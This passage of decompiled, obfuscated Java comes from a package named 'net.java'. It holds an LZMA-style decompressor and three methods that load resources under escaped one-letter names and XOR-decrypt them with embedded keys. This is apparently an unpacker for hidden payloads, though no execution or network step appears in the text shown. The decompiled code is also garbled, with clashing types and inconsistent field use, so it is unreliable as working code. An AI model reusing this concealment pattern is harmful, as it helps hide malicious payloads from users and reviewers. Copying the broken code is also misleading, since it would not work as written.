        object = (short[])object;
        int n = 0;
        while (n < ((Object)object).length) {
            object[n] = 1024;
            ++n;
        }
    }

    public l() {
        this.b = new short[4][];
        this.g = new short[114];
        this.h = new short[16];
        this.i = new short[2];
        this.c = new short[16][];
        this.d = new short[16][];
        this.j = new short[256];
        this.k = new short[2];
        this.e = new short[16][];
        this.f = new short[16][];
        this.l = new short[256];
        int n = 0;
        while (n < 4) {
            this.b[n] = new short[64];
            ++n;
        }
    }

    private int b(Object object) {
        object = (short[])object;
        int n = 31 - net.java.l.a(((Object)object).length);
        int n2 = 1;
        int n3 = n;
        while (n3 != 0) {
            n2 = (n2 << 1) + this.a(object, n2);
            --n3;
        }
        return n2 - (1 << n);
    }

    private static int a(int n) {
        if (n == 0) {
            return 32;
        }
        int n2 = 1;
        if (n >>> 16 == 0) {
            n2 += 16;
            n <<= 16;
        }
        if (n >>> 24 == 0) {
            n2 += 8;
            n <<= 8;
        }
        if (n >>> 28 == 0) {
            n2 += 4;
            n <<= 4;
        }
        if (n >>> 30 == 0) {
            n2 += 2;
            n <<= 2;
        }
        return n2 - (n >>> 31);
    }

    private boolean a(byte[] byArray, byte[] byArray2) {
        long l2 = byArray2.length;
        Object object = byArray;
        l l3 = this;
        this.c = object;
        l3.i = 13;
        object = byArray2;
        l3 = this;
        l3.a();
        l3.b = object;
        l3 = this;
        object = l3;
        l3.e = 0;
        object.c = 0;
        net.java.l.c(l3.a);
        net.java.l.c(l3.f);
        net.java.l.c(l3.b);
        net.java.l.c(l3.c);
        net.java.l.c(l3.d);
        net.java.l.c(l3.e);
        net.java.l.c(l3.g);
        object = l3;
        int n = 1 << object.j + object.k;
        int n2 = 0;
        while (n2 < n) {
            net.java.l.c(object.a[n2]);
            ++n2;
        }
        int n3 = 0;
        while (n3 < 4) {
            net.java.l.c(l3.b[n3]);
            ++n3;
        }
        net.java.l.c(l3.i);
        int n4 = 0;
        while (n4 < l3.m) {
            net.java.l.c(l3.c[n4]);
            net.java.l.c(l3.d[n4]);
            ++n4;
        }
        net.java.l.c(l3.j);
        net.java.l.c(l3.k);
        n4 = 0;
        while (n4 < l3.n) {
            net.java.l.c(l3.e[n4]);
            net.java.l.c(l3.f[n4]);
            ++n4;
        }
        net.java.l.c(l3.l);
        net.java.l.c(l3.h);
        l l4 = l3;
        l3.h = 0;
        l4.g = -1;
        n = 0;
        while (n < 5) {
            l4.h = l4.h << 8 | l4.a();
            ++n;
        }
        int n5 = 0;
        n = 0;
        int n6 = 0;
        int n7 = 0;
        int n8 = 0;
        long l5 = 0L;
        int n9 = 0;
        while (l2 < 0L || l5 < l2) {
            int n10 = (int)l5 & this.q;
            l l6 = this;
            if (l6.a(l6.a, (n5 << 4) + n10) == 0) {
                int n11;
                int n12;
                short[] sArray = this.a[(((int)l5 & this.l) << this.j) + ((n9 & 0xFF) >>> 8 - this.j)];
                if (!(n5 < 7)) {
                    n12 = this.a(n);
                    n10 = 1;
                    do {
                        n4 = n12 >> 7 & 1;
                        n12 = (byte)(n12 << 1);
                        n2 = this.a(sArray, (n4 + 1 << 8) + n10);
                        n10 = n10 << 1 | n2;
                        if (n4 == n2) continue;
                        while (n10 < 256) {
                            n10 = n10 << 1 | this.a(sArray, n10);
                        }
                        break;
                    } while (n10 < 256);
                    n9 = (byte)n10;
                } else {
                    n12 = 1;
                    while ((n12 = n12 << 1 | this.a(sArray, n12)) < 256) {
                    }
                    n9 = (byte)n12;
                }
                n10 = n9;
                l l7 = this;
                l7.a[l7.c++] = n10;
                if (l7.c >= l7.d) {
                    l7.b();
                }
                n5 = (n11 = n5) < 4 ? 0 : (n11 < 10 ? n11 - 3 : n11 - 6);
                ++l5;
                continue;
            }
            l l8 = this;
            if (l8.a(l8.b, n5) == 1) {
                n9 = 0;
                l l9 = this;
                if (l9.a(l9.c, n5) == 0) {
                    l l10 = this;
                    if (l10.a(l10.f, (n5 << 4) + n10) == 0) {
                        n5 = n5 < 7 ? 9 : 11;
                        n9 = 1;
                    }
                } else {
                    int n13;
                    l l11 = this;
                    if (l11.a(l11.d, n5) == 0) {
                        n13 = n6;
                    } else {
                        l l12 = this;
                        if (l12.a(l12.e, n5) == 0) {
                            n13 = n7;
                        } else {
                            n13 = n8;
                            n8 = n7;
                        }
                        n7 = n6;
                    }
                    n6 = n;
                    n = n13;
                }
                if (n9 == 0) {
                    int n14;
                    l l13 = this;
                    if (l13.a(l13.k, 0) == 0) {
                        l l14 = this;
                        n14 = l14.b(l14.e[n10]);
                    } else {
                        l l15 = this;
                        if (l15.a(l15.k, 1) == 0) {
                            l l16 = this;
                            n14 = 8 + l16.b(l16.f[n10]);
                        } else {
                            l l17 = this;
                            n14 = 8 + (8 + l17.b(l17.l));
                        }
                    }
                    n9 = n14;
                    n9 += 2;
                    n5 = n5 < 7 ? 8 : 11;
                }
            } else {
                int n15;
                n8 = n7;
                n7 = n6;
                n6 = n;
                l l18 = this;
                if (l18.a(l18.i, 0) == 0) {
                    l l19 = this;
                    n15 = l19.b(l19.c[n10]);
                } else {
                    l l20 = this;
                    if (l20.a(l20.i, 1) == 0) {
                        l l21 = this;
                        n15 = 8 + l21.b(l21.d[n10]);
                    } else {
                        l l22 = this;
                        n15 = 8 + (8 + l22.b(l22.j));
                    }
                }
                n9 = n15;
                n5 = n5 < 7 ? 7 : 10;
                l l23 = this;
                n15 = n9 += 2;
                n10 = l23.b(l23.b[(n15 -= 2) < 4 ? n15 : 3]);
                if (n10 >= 4) {
                    int n16;
                    int n17;
                    n4 = (n10 >> 1) - 1;
                    n = (2 | n10 & 1) << n4;
                    if (n10 < 14) {
                        n2 = 1;
                        n15 = 0;
                        n17 = 0;
                        while (n17 < n4) {
                            l l24 = this;
                            n16 = l24.a(l24.g, n - n10 - 1 + n2);
                            n2 = (n2 << 1) + n16;
                            n15 |= n16 << n17;
                            ++n17;
                        }
                        n += n15;
                    } else {
                        n10 = n4 - 4;
                        l l25 = this;
                        n4 = 0;
                        while (n10 != 0) {
                            l25.g >>>= 1;
                            n = l25.h - l25.g >>> 31;
                            l25.h -= l25.g & n - 1;
                            n4 = n4 << 1 | 1 - n;
                            if ((l25.g & 0xFF000000) == 0) {
                                l25.h = l25.h << 8 | l25.a();
                                l25.g <<= 8;
                            }
                            --n10;
                        }
                        int n18 = n + (n4 << 4);
                        l l26 = this;
                        short[] sArray = l26.h;
                        l25 = l26;
                        short[] sArray2 = sArray;
                        n10 = 31 - net.java.l.a(sArray2.length);
                        n = 1;
                        n2 = 0;
                        n17 = 0;
                        while (n17 < n10) {
                            n16 = l25.a(sArray2, n);
                            n = (n << 1) + n16;
                            n2 |= n16 << n17;
                            ++n17;
                        }
                        n = n18 + n2;
                        if (n < 0) {
                            if (n == -1) break;
                            return false;
                        }
                    }
                } else {
                    n = n10;
                }
            }
            if ((long)n >= l5 || n >= this.p) {
                return false;
            }
            n4 = n9;
            n10 = n;
            l l27 = this;
            if ((n10 = l27.c - n10 - 1) < 0) {
                n10 += l27.d;
            }
            while (n4 != 0) {
                if (n10 >= l27.d) {
                    n10 = 0;
                }
                l27.a[l27.c++] = l27.a[n10++];
                if (l27.c >= l27.d) {
                    l27.b();
                }
                --n4;
            }
            l5 += (long)n9;
            n9 = this.a(0);
        }
        this.b();
        this.a();
        this.c = null;
        return true;
    }

    private static void d(Object object) {
        object = (short[])object;
        int n = 0;
        while (n < ((Object)object).length) {
            object[n] = false;
            ++n;
        }
    }

    private static void e(Object object) {
        object = (short[][])object;
        int n = 0;
        while (n < ((Object)object).length) {
            if (object[n] != null) {
                net.java.l.d(object[n]);
            }
            ++n;
        }
    }

    private void c() {
        byte[] byArray = this.a;
        int n = 0;
        while (n < byArray.length) {
            byArray[n] = 0;
            ++n;
        }
        this.c = 0;
        this.d = 0;
        this.e = 0;
        this.b = null;
        this.g = 0;
        this.h = 0;
        this.c = null;
        this.j = 0;
        this.k = 0;
        this.l = 0;
        net.java.l.e(this.a);
        net.java.l.d(this.a);
        net.java.l.d(this.b);
        net.java.l.d(this.b);
        net.java.l.d(this.c);
        net.java.l.d(this.d);
        net.java.l.d(this.e);
        net.java.l.d(this.f);
        net.java.l.e(this.b);
        net.java.l.d(this.g);
        net.java.l.d(this.h);
        net.java.l.d(this.i);
        net.java.l.e(this.c);
        net.java.l.e(this.d);
        net.java.l.d(this.j);
        this.m = 0;
        net.java.l.d(this.k);
        net.java.l.e(this.e);
        net.java.l.e(this.f);
        net.java.l.d(this.l);
        this.n = 0;
        this.o = 0;
        this.p = 0;
        this.q = 0;
    }

    public static byte[] b(byte[] byArray) {
        l l2 = null;
        try {
            boolean bl;
            Object object = net.java.l.a(byArray, 5);
            l2 = new l();
            byte[] byArray2 = object;
            object = l2;
            if (byArray2.length < 5) {
                bl = false;
            } else {
                boolean bl2;
                int n = byArray2[0] & 0xFF;
                int n2 = n % 9;
                int n3 = (n /= 9) % 5;
                n /= 5;
                int n4 = 0;
                int n5 = 0;
                while (n5 < 4) {
                    n4 += (byArray2[n5 + 1] & 0xFF) << (n5 << 3);
                    ++n5;
                }
                int n6 = n2;
                int n7 = n3;
                n3 = n;
                n2 = n7;
                n = n6;
                byArray2 = object;
                if (n > 8 || n2 > 4 || n3 > 4) {
                    bl2 = false;
                } else {
                    n5 = n;
                    byte[] byArray3 = byArray2;
                    if (byArray2.a == null || byArray3.j != n5 || byArray3.k != n2) {
                        byArray3.k = n2;
                        byArray3.l = (1 << n2) - 1;
                        byArray3.j = n5;
                        n2 = 1 << byArray3.j + byArray3.k;
                        byArray3.a = new short[n2][];
                        n5 = 0;
                        while (n5 < n2) {
                            byArray3.a[n5] = new short[768];
                            ++n5;
                        }
                    }
                    n = 1 << n3;
                    n2 = byArray2.m;
                    while (n2 < n) {
                        byArray2.c[n2] = new short[8];
                        byArray2.d[n2] = new short[8];
                        ++n2;
                    }
                    byArray2.m = n2;
                    n2 = byArray2.n;
                    while (n2 < n) {
                        byArray2.e[n2] = new short[8];
                        byArray2.f[n2] = new short[8];
                        ++n2;
                    }
                    byArray2.n = n2;
                    byArray2.q = n - 1;
                    bl2 = true;
                }
                if (!bl2) {
                    bl = false;
                } else {
                    n = n4;
                    byArray2 = object;
                    if (n < 0) {
                        bl = false;
                    } else {
                        if (byArray2.o != n) {
                            byArray2.o = n;
                            byArray2.p = Math.max(byArray2.o, 1);
                            n3 = Math.max(byArray2.p, 4096);
                            byte[] byArray4 = byArray2;
                            if (byArray4.a == null || byArray4.d != n3) {
                                byArray4.a = new byte[n3];
                            }
                            byArray4.d = n3;
                            byArray4.c = 0;
                            byArray4.e = 0;
                        }
                        bl = true;
                    }
                }
            }
            if (!bl) {
                throw new IllegalArgumentException();
            }
            long l3 = 0L;
            int n = 0;
            while (n < 8) {
                int n8 = byArray[n + 5] & 0xFF;
                l3 |= (long)n8 << (n << 3);
                ++n;
            }
            byte[] byArray5 = new byte[(int)l3];
            if (!l2.a(byArray, byArray5)) {
                l2.c();
                return null;
            }
            byArray = byArray5;
            l2.c();
            return byArray;
        }
        catch (Throwable throwable) {
            if (l2 != null) {
                l2.c();
            }
            throw throwable;
        }
    }

    private static byte[] a(long l2) {
        byte[] byArray = new byte[8];
        byte[] byArray2 = byArray;
        byArray[0] = (byte)(l2 >>> 56);
        byArray2[1] = (byte)(l2 >>> 48);
        byArray2[2] = (byte)(l2 >>> 40);
        byArray2[3] = (byte)(l2 >>> 32);
        byArray2[4] = (byte)(l2 >>> 24);
        byArray2[5] = (byte)(l2 >>> 16);
        byArray2[6] = (byte)(l2 >>> 8);
        byArray2[7] = (byte)l2;
        return byArray2;
    }

    private static byte[] a(byte[] byArray, int n, int n2) {
        byte[] byArray2 = new byte[n2 -= n];
        System.arraycopy(byArray, n, byArray2, 0, Math.min(byArray.length - n, n2));
        return byArray2;
    }

    public static byte[] a(byte[] byArray, int n) {
        byte[] byArray2 = new byte[n];
        System.arraycopy(byArray, 0, byArray2, 0, Math.min(byArray.length, n));
        return byArray2;
    }

    public static byte[] a() {
        Object object = new StringBuilder();
        ((StringBuilder)object).append('\\');
        ((StringBuilder)object).append('a');
        object = net.java.l.a(c, ((StringBuilder)object).toString());
        byte[] byArray = net.java.l.a(c);
        int n = 0;
        while (n < ((Object)object).length) {
            Object object2 = object;
            int n2 = n;
            object2[n2] = (byte)(object2[n2] ^ byArray[n % 8]);
            ++n;
        }
        return object;
    }

    public static byte[] b() {
        Object object = new StringBuilder();
        ((StringBuilder)object).append('\\');
        ((StringBuilder)object).append('b');
        object = net.java.l.a(b, ((StringBuilder)object).toString());
        byte[] byArray = net.java.l.a(b);
        int n = 0;
        while (n < ((Object)object).length) {
            Object object2 = object;
            int n2 = n;
            object2[n2] = (byte)(object2[n2] ^ byArray[n % 8]);
            ++n;
        }
        return object;
    }

    public static byte[] c() {
        Object object = new StringBuilder();
        ((StringBuilder)object).append('\\');
        ((StringBuilder)object).append('c');
        object = net.java.l.a(a, ((StringBuilder)object).toString());
        byte[] byArray = net.java.l.a(a);
        int n = 0;
        while (n < ((Object)object).length) {
            Object object2 = object;
            int n2 = n;
            object2[n2] = (byte)(object2[n2] ^ byArray[n % 8]);
            ++n;
        }
        return object;
    }
}
